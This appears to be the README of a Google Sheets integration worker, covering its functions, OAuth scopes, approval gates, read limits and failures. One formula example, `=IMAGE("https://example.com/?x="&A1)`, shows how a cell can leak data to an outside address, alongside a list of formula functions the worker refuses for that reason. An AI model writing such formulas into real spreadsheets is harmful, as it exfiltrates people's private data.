# google-sheets

A person's Google Sheets as functions on the engine: what a spreadsheet holds, the values of its ranges, writing, appending and clearing cells, making spreadsheets, changing their tabs, formatting and structure, and developer metadata, for any Google account connected through [`connect`](https://github.com/JustYannicc/iii-workers/tree/main/workers/connect).

iii's stock `document` worker turns Office files into Markdown, and nothing in iii edits a spreadsheet, so Sheets is not a backend of a stock layer: everything that reads or edits cells of a Google Sheet is here. A Sheet as one CSV is Drive's export (`google-drive::files::read`); an `.xlsx` from `google-sheets::spreadsheets::export` can go to `document::to-markdown`.

Sheets is a service of the Google suite. One Google sign-in serves [Gmail](https://github.com/JustYannicc/iii-workers/tree/main/workers/gmail), [Google Drive](https://github.com/JustYannicc/iii-workers/tree/main/workers/google-drive), Sheets and any other Google service a person turns on; turning one on later asks Google only for what it adds. The worker holds no token.

## Install

```sh
iii call compose::add worker=google-sheets worker=connect worker=google-drive
```

`google-drive` makes a spreadsheet, blank or from a file, and downloads one; without it `google-sheets::spreadsheets::create`, `::import` and `::export` fail with `ServiceUnavailable`.

## Quickstart

With a Google account connected and Sheets turned on for it (see Configuration):

```sh
iii call google-sheets::spreadsheets::read spreadsheet_id=<id> range='Sheet1!A1:D20'
# { "spreadsheet": { "account": "work", "accounts": ["work"], "title": "Expenses",
#   "tabs": [ { "title": "Sheet1", "sheet_id": 0, "index": 0, "rows": 1000, "columns": 26, "hidden": false, "type": "GRID" } ],
#   "values": { "range": "Sheet1!A1:D20", "major_dimension": "ROWS", "rows": [ ["Date", "Item", "Amount"], … ],
#   "truncated": false, "rest_range": null } }, "missed": [] }

iii call google-sheets::values::append account=work spreadsheet_id=<id> range=Sheet1 rows='[["2026-12-08","Coffee",3.5]]'
# { "range": "Sheet1!A42:C42", "rows": 1, "columns": 3, "cells": 3, "table_range": "Sheet1!A1:C41" }
```

## Configuration

| Setting | Default | Does |
| --- | --- | --- |
| `maxCells` | 10000 | Most cells one read returns, over all its ranges; see [How much a read returns](#how-much-a-read-returns) |

Change it with `configuration::set` on the entry `default-google-sheets` in the default Compose namespace (`google-sheets` when started directly).

### Connect an account

Google lets no app register itself, so whoever runs the engine sets up one Google OAuth app once (connect's README, "Setting up a suite that needs an OAuth app"), with the **Google Sheets API** and the **Google Drive API** (which makes a new spreadsheet) enabled in its Google Cloud project. Open **Connections** in iii's console. If the account is new, choose **Connect Google** and sign in. The list that opens has the services to ask for ticked. If Google Sheets is off for an account, choose **Choose services** in the account's menu, tick it and approve access at Google.

```sh
pnpm call connect::accounts::sign-in '{"service":"google-sheets","account":"work"}'   # the link to open
```

For the API, Sheets asks Google for one scope, `https://www.googleapis.com/auth/spreadsheets`: see, edit, create and delete every spreadsheet of the account. Google classes it as sensitive, not restricted. It covers what the Sheets API does here, including `spreadsheets.batchUpdate`, copying tabs and developer metadata (each method's reference lists it). `spreadsheets.readonly` would not cover the writes, and a scope added later makes every account sign in again. A new spreadsheet is made by Drive, since `spreadsheets.create` cannot skip an organisation's [default of opening new files to everyone in it](https://knowledge.workspace.google.com/admin/drive/set-general-access-sharing-options-for-your-organization). `google-sheets::spreadsheets::create`, `::export` and `::import` go through `google-drive`, so the account needs Google Drive turned on too (Drive's own scope, which Google classes as restricted); without it they fail with `SignInRequired`, whose link turns it on. Without `account`, they act as Sheets' default account, named to `google-drive`.

### Google's own tools

`spreadsheets::export` passes Drive's questions back as `QuestionOpen` and gives a `.txt` file with `left_out` when Google gives plain text for a CSV request. On these accounts, creating or importing a spreadsheet stops before a Drive request.

For an account whose agents use [Google's Sheets tools](https://developers.google.com/workspace/sheets/api/reference/mcp), enable the Sheets MCP server in the Google Cloud project. Its [sign-in](https://developers.google.com/workspace/guides/configure-mcp-servers) asks for `drive.readonly`, `drive.file`, `spreadsheets.readonly` and `spreadsheets`. Each account goes its own way throughout a read. A refused tool call never goes on to the API.

- `spreadsheets::get`, `spreadsheets::structure` and `cells::get` ask `get_spreadsheet` for the same fields as the API. A cell's formula, note, link, format, validation and chips still come from the grid. The tool describes its answer as the same spreadsheet resource, so no fields are dropped for this route.
- `spreadsheets::read` asks `get_spreadsheet` for the tabs, then `get_values` for a requested range only as the first account that could open the spreadsheet. Without a range, `values` is still null.
- `values::get` and `values::batch-get` ask `get_values` once per range, at most four at a time. A batch keeps the order and duplicates requested. A failure fails the whole batch. Separate reads can see edits between calls.
- `spreadsheets::get-by-data-filter` and `values::batch-get-by-data-filter` take **one** `a1_range` filter through these tools. Google offers no grid or developer metadata filter here, and separate reads cannot preserve how Google groups and orders several matches.
- `get_values` gives rows (`major_dimension: ROWS`) in the default display format. The worker refuses `COLUMNS`, `FORMULA`, `UNFORMATTED_VALUE` and either `date_time_render_option` before asking Google. Use `cells::get` for formulas. When Google gives a range without values, `rows` is empty. A missing range, a missing spreadsheet or an unreadable answer fails with `UnexpectedAnswer`.

## Functions

Every function takes `account`, the name of a connected Google account, and uses the default account without it. `google-sheets::spreadsheets::read` is the exception: without `account` it asks every connected account with Sheets turned on whether it can open the spreadsheet, reads it once as the first that can, names them all in `accounts`, and lists the others in `missed`. A spreadsheet's id is the same in every account, so its values are read only once.

| Function | Does |
| --- | --- |
| `google-sheets::spreadsheets::read` | A spreadsheet's tabs (title, sheet id, size) and, given a range, its values, found in whichever account can open it |
| `google-sheets::spreadsheets::get` | Title, locale, time zone, tabs and named ranges; no cells |
| `google-sheets::spreadsheets::structure` | How it is built, in Google's shapes: settings, theme, named ranges, data sources, and per tab frozen rows, gridlines, merges, conditional formats, filters and filter views, protected ranges, charts, alternating colors, groups, slicers, tables, developer metadata |
| `google-sheets::spreadsheets::get-by-data-filter` | The same, and the cells data filters select, as shown, tab by tab |
| `google-sheets::spreadsheets::create` | Makes a spreadsheet, with the tabs named, through `google-drive::files::create` (writes) |
| `google-sheets::spreadsheets::export` | Downloads it, base64: xlsx or pdf through `google-drive::files::download`, csv of the first tab through `google-drive::files::read`; one tab, ods, tsv and zipped HTML fail with `NotOffered` |
| `google-sheets::spreadsheets::import` | Makes a new spreadsheet from a csv or tsv file without a function in it, or an Excel workbook whose formulas reach no address, through `google-drive::files::upload`, which reads it through and converts it (up to 5 MB). Any other file is refused: `google-drive::files::upload` keeps it as it is, and `google-drive::files::copy-any` with `convert_to` makes it a Google Sheet once the person approved. Into an existing spreadsheet fails with `NotOffered` (writes) |
| `google-sheets::spreadsheets::batch-update` | Google's batchUpdate requests, those that change what is inside a spreadsheet, its title and settings included ([which](#what-runs-and-what-asks)): formatting, borders, merges, rows and columns, rules, charts, named ranges, developer metadata; all or none, answering in `before` what the version history may not keep (writes) |
| `google-sheets::protected-ranges::change` | Protects a range, changes who may edit a protected one, or takes the protection off. Asks the person first |
| `google-sheets::tabs::add` | Adds a tab (writes) |
| `google-sheets::tabs::rename` | Renames a tab, answering its title before (writes) |
| `google-sheets::tabs::delete` | Deletes a tab and its cells, answering in `before` the named ranges, filter views and developer metadata that went with it (writes) |
| `google-sheets::tabs::copy` | Copies a tab within its spreadsheet (writes) |
| `google-sheets::tabs::copy-any` | Copies a tab into another spreadsheet. Asks the person first |
| `google-sheets::cells::get` | What a person sees in a range's cells beyond values: formula, note, link, format, dropdown or checkbox rule, smart chips |
| `google-sheets::values::get` | The values of one range, with Google's render options |
| `google-sheets::values::batch-get` | The values of several ranges at once |
| `google-sheets::values::batch-get-by-data-filter` | The values data filters select |
| `google-sheets::values::update` | Overwrites a range with rows of values (writes) |
| `google-sheets::values::update-any-formula` | Overwrites a range, given with its tab, with formulas that may reach outside the spreadsheet, each call approved by the person |
| `google-sheets::values::batch-update` | Overwrites several ranges in one request (writes) |
| `google-sheets::values::batch-update-by-data-filter` | Overwrites what data filters select (writes) |
| `google-sheets::values::append` | Adds rows after the last row of a table (writes) |
| `google-sheets::values::clear` | Empties a range, keeping its formatting (writes) |
| `google-sheets::values::batch-clear` | Empties several ranges (writes) |
| `google-sheets::values::batch-clear-by-data-filter` | Empties what data filters select (writes) |
| `google-sheets::developer-metadata::get` | One developer metadata entry by id |
| `google-sheets::developer-metadata::search` | The developer metadata data filters match |

An export says `blanked: true` when something in it was changed on the way, so it is not byte for byte what Google sent.

Ranges are A1 notation (`Sheet1!A1:D20`, `'My tab'!B:B`), a tab's name for all of it, or a named range. Quote a tab name with spaces, or one that reads as a cell (`'Q1'!A1:B2`): bare, `Q1` is cell Q1 of the first tab. Writes store values as given (`RAW`) unless `value_input_option` is `USER_ENTERED`, so text an agent copies from elsewhere never runs as a formula by accident. In rows to write, `null` leaves a cell as it is and `""` empties it.

**Formulas.** A formula can send cells away: `=IMAGE("https://example.com/?x="&A1)` asks an address that holds what is in A1. So with `USER_ENTERED` the functions that write take only formulas made of Google's own functions, by their English names, that reach no address (`google-suite/formulas`). `IMAGE`, the `IMPORT` functions, `AI`, a script's or a named function, a function handed over by its name, a name in another language and any formula over 8,000 characters are refused before anything is written, and `google-sheets::values::update-any-formula` types them once the person approved exactly that call. The line says such a formula whole, and counts the other cells where they do not fit. Google asks the address in `IMAGE` and the `IMPORT` functions by itself when the spreadsheet is opened, so the line also says where each leads: what is odd about an address written in the formula, that cells are put into one of which only the host is written, and that nobody can judge where it goes when a cell, a reference or an unknown function decides that. A `HYPERLINK` beside it is said the same way. So every call of it runs only once the person was shown the whole call, as on [Inbox's decision page](https://github.com/JustYannicc/iii-workers/tree/main/workers/inbox#deciding-a-held-call), on an engine that gives this worker the gate's [receipt key](https://github.com/JustYannicc/iii-workers/blob/main/packages/person-approval/README.md); any other approval is refused as `not_shown_in_full`. `HYPERLINK` passes: it opens nothing until somebody clicks. Every formula in a `google-sheets::spreadsheets::batch-update` request is held to the same: in cells, rules, conditional formats, filters, pivot tables and the names of a table's columns. What a spreadsheet's formulas already do with the cells written is not looked at.

### What runs and what asks

An edit inside a spreadsheet runs without asking: it gives nobody access, and a person can bring back an [earlier version](https://support.google.com/docs/answer/190843), which no function here can. Google does not say whether that brings back named ranges, filter views and developer metadata too, so `google-sheets::spreadsheets::batch-update` answers in `before` the named ranges and filter views it changed or deleted, the developer metadata it changed, and the title and settings, as Google had them. What goes with a deleted tab, row or column is there too, `updateSheetProperties` with a smaller grid included, and so is every named range and filter view that changed or moved on a tab where rows, columns or cells were deleted, or whose table or named range is gone; `google-sheets::tabs::delete` answers the same for its tab. Each names its old place and lands on whatever is there now: put the tab, row or column back first, where it was, then what was on it. The tab needs the same `sheetId`, which `addSheet` takes, or the ids in what comes back have to be changed. `cutPaste` and `moveDimension` may also change named ranges and filter views, and `deleteTable` takes [the table's contents](https://developers.google.com/workspace/sheets/api/guides/tables) with it: neither is looked at beyond the filter views built on that table. Developer metadata that only another app can see goes with its place unseen. Developer metadata that `deleteDeveloperMetadata` deletes comes in Google's own reply instead. `before` is how it was ahead of the whole batch, and where an earlier request of the batch makes that uncertain, `missing` says what isn't there. It also says so when Google's answer is too large to hand on: the batch is done then, so don't send it again. Google takes only one of a filter view's `range`, `namedRangeId` and `tableId`, so give back one. List the fields to change rather than `fields: "*"`: Google [advises against it](https://developers.google.com/workspace/sheets/api/guides/field-masks), since a field named without a value is cleared. `deleteRange`, `insertRange` and `cutPaste` move cells, also into and out of a protected range, as far as Google lets the account edit there. What gives or takes a right, shows somebody something new or may send cells away runs only on the person's approval of exactly that call ([`person-approval`](https://github.com/JustYannicc/iii-workers/tree/main/packages/person-approval)): `google-sheets::values::update-any-formula`, `google-sheets::tabs::copy-any` and `google-sheets::protected-ranges::change`. Such a call names the spreadsheet, the tab and who may edit as Google has them. A protection names people among those who can edit the file and lets in nobody else. An [owner of the file](https://support.google.com/docs/answer/1218656) may always edit there, named or not; a file in a shared drive has none. Google may keep the account's own right as well: its pages for [Apps Script](https://developers.google.com/apps-script/reference/spreadsheet/protection) say so, those for this API don't say. The line says both, and the answer gives who may edit as Google has it afterwards. Once the person approved, the worker reads them again and changes nothing when Google has them otherwise (`NotWhatWasApproved`). A call that names more than the 256 characters a person is shown can hold is refused, and so is a field a function does not take, by its name.

`google-sheets::spreadsheets::batch-update` takes a list of kinds (`src/contracts/requests.ts`) and, at any depth, the fields Google documents for them (`src/contracts/google-fields.ts`), so one Google adds is refused until somebody looked at it. What the table names is refused too when the call does not say it, with the way that says it:

| Request | What it takes |
| --- | --- |
| `updateCells` with a range | Only one with its ends whose every cell the rows have; with `start` it writes the cells given and no other. To empty cells: `repeatCell` with an empty cell and the fields to empty, or `google-sheets::values::clear` for their values |
| `updateConditionalFormatRule` with a rule | `deleteConditionalFormatRule` and `addConditionalFormatRule` at the same index, in the same call; without one it moves the rule |
| `setDataValidation` without a rule, or with one without a condition | `resets` says `setDataValidation.rule` |
| `updateChartSpec` | The chart is read first (`src/replaced.ts`): each field it has and the new form leaves out is in `resets`, such as `updateChartSpec.title`, or the batch is refused by its name. Google says that [editing a chart](https://developers.google.com/workspace/sheets/api/samples/charts) may also reset settings its API cannot show, such as axis label formatting; those nobody can name |
| `setBasicFilter` | The same for the one filter a tab has, such as `setBasicFilter.criteria.2` for its third column; `clearBasicFilter` before it in the call takes the old one off. On a tab or table the call makes first there is nothing to lose; on a tab it copies, the filter goes in a call after it |
| Any other with `fields` | Each field named there, where `*` is every field, has a value or is in `resets`, such as `updateSheetProperties.tabColor`. An empty cell says itself that it is emptied of the fields named. Cells, and the title and settings, take no `*`, which also covers what this worker does not take; `appendCells` writes below what is there |

Two things are not refused. A field given only in part, such as `userEnteredFormat` with `textFormat` alone, may lose its other parts, and a shorter list what it leaves out: name the deepest fields, such as `userEnteredFormat.textFormat.bold`. And what somebody changes on a chart or filter between that look and the batch is not seen, since Sheets has no revision to hold a batch to.

Not on the list of kinds:

| Request | Instead |
| --- | --- |
| `addProtectedRange`, `updateProtectedRange`, `deleteProtectedRange` | `google-sheets::protected-ranges::change` |
| Comments and replies | `google-drive::comments::create`, `google-drive::replies::create` and the like, on the whole file |
| `pasteData`, `autoFill`, `findReplace`, `textToColumns`, and `copyPaste` but for `PASTE_VALUES` and `PASTE_FORMAT` | They may make a formula nobody has read: `google-sheets::values::update` |
| Connected databases (`addDataSource` and the like), and deleting or copying their tab | Google Sheets itself: each query is [charged to a Google Cloud project](https://developers.google.com/workspace/sheets/api/reference/rest/v4/spreadsheets#BigQueryDataSourceSpec) |
| Smart chips, and the setting that lets formulas reach outside | Google Sheets itself |
| Changing a named range or table while one of the spreadsheet's is protected, whose protection would move with it | `google-sheets::protected-ranges::change`, or Google Sheets itself |

A spreadsheet [published to the web](https://support.google.com/docs/answer/183965) shows an edit there by itself, unless whoever published it turned that off. No edit looks whose spreadsheet it is.

A tab is named by its sheet id (from `google-sheets::spreadsheets::get`), not its title. A data filter is one of `a1_range`, `grid_range` (a tab's rows and columns by number, from 0, the end left out) or `developer_metadata_lookup` (the rows, columns or tabs that matching developer metadata is attached to); the filter functions take a list, and an item matching any of them counts. `google-sheets::spreadsheets::batch-update` takes Google's own [Request](https://developers.google.com/workspace/sheets/api/reference/rest/v4/spreadsheets/request) objects in Google's camelCase, each with a single key naming its kind. Developer metadata is made, changed and deleted through it (`createDeveloperMetadata`, `updateDeveloperMetadata`, `deleteDeveloperMetadata`).

```sh
pnpm --filter connect dev
pnpm --filter google-sheets dev
pnpm call google-sheets::spreadsheets::read '{"spreadsheet_id":"<id>","range":"Sheet1!A1:D20"}'
pnpm call google-sheets::values::append '{"account":"work","spreadsheet_id":"<id>","range":"Sheet1","rows":[["2026-12-08","Coffee",3.5]]}'
```

### How much a read returns

A read returns at most `maxCells` cells (10,000 unless set) over all its ranges (the values functions, `google-sheets::cells::get` and `google-sheets::spreadsheets::get-by-data-filter`). Cell details carry formats and rules besides values, so `google-sheets::cells::get` is heavier per cell: keep its ranges small. Whole rows are kept up to it (whole columns, when read with `major_dimension` `COLUMNS`), and the first row even if it exceeds the cell count. On both routes, the whole answer must also fit in 80,000 bytes of JSON. If even the first row and the details around it are too large, the read fails with `AnswerTooLarge`. Ask for fewer columns. A range cut short says `truncated: true`. For values and cell details, `rest_range` names what was left out, such as `Sheet1!A101:D1000`, to read next. Each grid in `spreadsheets::get-by-data-filter` has its own `truncated` flag. Use `values::batch-get-by-data-filter` for the continuation range.

The cap trims what the worker answers, not what Google sends it: a whole tab of a million cells still travels from Google through connect, and may run into connect's 30-second limit. Ask for a bounded range (`Sheet1!A1:F500`) when a tab is big; `google-sheets::spreadsheets::get` gives each tab's size.

```sh
pnpm call configuration::set '{"id":"default-google-sheets","value":{"maxCells":2000}}'
```

On the API, `google-sheets::values::batch-get` sends its ranges in a JSON body to `values:batchGetByDataFilter`, not to `values:batchGet`, which takes each range as a repeated `ranges` query key that `connect::request` cannot send. Google promises no order for that answer, so the worker puts the ranges back in the order asked, by the filter each answer names. `google-sheets::values::batch-get-by-data-filter` answers in Google's order, one range per match.

## Failures

| Failure | Means | What helps |
| --- | --- | --- |
| `AccountNotFound` | No Google account is connected, or none has that name | A person opens its `sign_in_url` |
| `SignInRequired` | The sign-in was revoked, or Sheets is not turned on for the account | A person opens its `sign_in_url` |
| `ServiceUnavailable` | Google or connect could not be reached; the sign-in is kept | Try again later |
| `ServiceRefused` | A tool does not take an option or filter, or Google answered with an error: 404 for a spreadsheet the account cannot open, 400 for a range it cannot parse | Read its `reason` |
| `ToolRefused` | Google refused a tool call | Check `by` for a person’s decision, an administrator’s policy or a limit |
| `QuestionOpen` | Google needs an answer from the person | Once they answer, repeat the same call |
| `ToolNotListed` | Connect does not yet know the tool | Try again after the worker registers |
| `AnswerTooLarge` | The reply is too large to pass on | Ask for a smaller range |
| `UnexpectedAnswer` | Google answered with something this worker cannot read | For a write, look before sending it again: it may have happened |
| `NeedsPersonApproval` | The function asks first and the person has not approved exactly this call | Ask the person; its `reason` says which case it is |
| `NotWhatWasApproved` | Google has something else than the approved call says; nothing was changed | Read it again and ask with what it says now |
| `NotOffered` | Google's API does not offer this yet; it names why and the planned route | Tell the person; see "What Google's API does not offer" |

## Permissions

The reads change nothing, but they read a person's spreadsheets, so none is open to agents without approval until a rule decides what an agent may read unattended. The worker itself holds the functions that [ask](#what-runs-and-what-asks) to the person's approval; keep them in approval-gate's `always_ask`, where no mode or grant lifts it. The other writes run without asking: `google-sheets::tabs::delete` and a `deleteSheet` request take a tab and its cells away, and only Google Sheets' version history brings them back. The worker's own `on-config-change` function re-reads the settings; agents may not call it.

## What Google's API does not offer

What a person can do in Google Sheets and the API cannot is a function all the same, under the name it keeps once a route is built. Until then each fails with `NotOffered` (`capability`, `reason`, `route`), so a caller sees the gap and what will close it; export and import work in part already, as their rows say.

| Function | Planned route |
| --- | --- |
| `google-sheets::versions::restore`, `google-sheets::versions::name` | iii's browser worker on Google's page (File > Version history): Drive's revisions API lists and exports versions but cannot restore or name one |
| `google-sheets::cells::history` | Browser worker: right-click > Show edit history |
| `google-sheets::named-functions::list`, `google-sheets::named-functions::create` | Browser worker: Data > Named functions |
| `google-sheets::images::insert` | Apps Script's `Sheet.insertImage` through a `google-apps-script` service, or the browser worker (Insert > Image over cells). An image in a cell works now: `=IMAGE(url)` through `google-sheets::values::update-any-formula`, which asks the person |
| `google-sheets::drawings::insert` | Browser worker: Insert > Drawing |
| `google-sheets::scripts::create` | The Apps Script API as a `google-apps-script` service on connect (script.googleapis.com, its own origin and scopes): `projects.create` with the spreadsheet as parent |
| `google-sheets::forms::link` | Apps Script's `Form.setDestination` through a `google-apps-script` service, or the browser worker (Tools > Create a new form); the Forms API cannot set a response destination |
| `google-sheets::notifications::set` | Browser worker: Tools > Notification settings |
| `google-sheets::spelling::check` | Browser worker: Tools > Spelling |
| `google-sheets::gemini::ask` | Browser worker: the Gemini side panel |
| `google-sheets::chips::extract` | Browser worker: Data > Data extraction |
| `google-sheets::spreadsheets::export` (one tab, print settings, ods, tsv, zipped HTML) | One tab and print settings: Google's export address on docs.google.com as a second origin. ods, tsv and zipped HTML: `google-drive::files::download` once it takes those export types, which Drive's `files.export` offers. xlsx, pdf and the first tab as csv work now |
| `google-sheets::activity::get` | Browser worker: Tools > Activity dashboard; the Drive Activity API reports edits, not views |
| `google-sheets::timelines::create` | Browser worker: Insert > Timeline |
| `google-sheets::add-ons::install` | Browser worker: Extensions > Add-ons |
| `google-sheets::spreadsheets::copy` | google-drive (Drive's origin and scopes): `google-drive::files::copy-any`, which needs the person's approval |
| `google-sheets::spreadsheets::share` | google-drive: `google-drive::permissions::list`, then `::create`, `::update` or `::delete`, which ask the person |
| `google-sheets::spreadsheets::publish` | google-drive: `google-drive::revisions::update-any` on the latest version, which asks the person |
| `google-sheets::spreadsheets::move` | google-drive: `google-drive::files::update` with the new folder, or `::update-any`, which asks, when others have the file or a folder |
| `google-sheets::spreadsheets::trash` | google-drive: `google-drive::files::update` with `trashed`, or `::update-any`, which asks, where others have it too, it is published to the web, the account may not take it out again, or Drive does not say |
| `google-sheets::spreadsheets::import` (into an existing spreadsheet) | `google-sheets::spreadsheets::import` into a new spreadsheet, then its tab copied in with `google-sheets::tabs::copy-any`, which asks the person, and the new one trashed. Rows into an existing tab work now: `google-sheets::values::update` with `USER_ENTERED` |
| `google-sheets::spreadsheets::email` | The file from `google-sheets::spreadsheets::export` (or `google-drive::files::download`), then a Gmail draft with it attached; a note to collaborators through the browser worker |
| `google-sheets::versions::list` | google-drive: `google-drive::revisions::list` |
| `google-sheets::comments::list` | google-drive: `google-drive::comments::list` |
| `google-sheets::comments::add` | On the whole spreadsheet, google-drive: `google-drive::comments::create`, `::update`, `::delete`, `google-drive::replies::create`. On a cell, the browser worker: Drive cannot put a comment on a cell |
| `google-sheets::chips::insert-file` | The `drive.file` scope added to google-sheets (every account signs in again), then `updateCells` with a rich link chip |

A browser route needs the account signed in to Google in the browser worker's profile, once, by a person; nothing here signs in. Finding a spreadsheet by name and its file details are Drive's search and get (`google-drive::files::search`, `google-drive::files::get`).
